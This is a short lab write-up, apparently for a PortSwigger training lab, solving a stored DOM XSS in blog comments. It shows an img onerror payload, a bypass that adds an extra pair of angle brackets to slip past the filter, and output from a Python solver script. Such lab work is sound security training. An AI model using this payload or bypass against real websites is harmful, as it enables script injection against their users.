# Lab: Stored DOM XSS

### Instructions

This lab demonstrates a stored DOM vulnerability in the blog comment functionality. To solve this lab, exploit this vulnerability to call the `alert()` function. 

### Solution

Making a comment on a blog post attempting XSS fails:

```html
<img src=1 onerror=alert(1)>
```

We can try adding in another pair of angle brackets:

```html
<><img src=1 onerror=alert(1)>
```

Which bypasses the filtering in place and triggers an alert.

This solves the lab.


### Python Solution

See `xss_13.py`.

```
┌──(ryan㉿kali)-[~/PortSwigger_Labs/Cross-Site_Scripting/XSS_13_stored_dom_xss]
└─$ python xss_13.py https://0ac70099044b6b2f80b095c000cd00f8.web-security-academy.net/
[*] Performing stored DOM XSS to trigger an alert
[+] Payload is: <><img src=1 onerror=alert(1)>
[+] Lab solved!
```